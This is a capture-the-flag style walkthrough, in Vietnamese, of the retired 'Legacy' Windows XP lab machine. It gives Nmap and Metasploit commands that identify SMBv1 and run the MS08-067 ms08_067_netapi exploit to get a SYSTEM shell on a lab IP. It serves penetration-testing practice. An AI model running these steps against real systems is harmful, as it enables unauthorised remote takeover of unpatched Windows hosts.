# Legacy

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Easy
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap (SMB 445)` → `Metasploit smb_version (Windows XP SP3)` → `Khai thác MS08-067 (ms08_067_netapi)` → `SYSTEM Shell`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:

```bash
sudo nmap -sV -sC -oA nmap 10.129.227.181
```

![step-01](images/step-01.png)

## 1.2 Kiểm tra phiên bản SMB

Sử dụng `auxiliary/scanner/smb/smb_version` trong Metasploit để xác định chính xác hệ điều hành:

```text
msfconsole
use auxiliary/scanner/smb/smb_version
set RHOSTS 10.129.227.181
run
```

![step-02](images/step-02.png)

Kết quả xác định mục tiêu là **Windows XP SP3** (SMBv1):

![step-03](images/step-03.png)

# 2. Exploit

## 2.1 Khai thác MS08-067 (Metasploit)

Sử dụng module `exploit/windows/smb/ms08_067_netapi` để khai thác trực tiếp lỗ hổng SMB và lấy shell quyền `SYSTEM`:

```text
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 10.129.227.181
set LHOST 10.10.15.80
run
shell
```

![step-04](images/step-04.png)

![step-05](images/step-05.png)

![step-06](images/step-06.png)

![step-07](images/step-07.png)
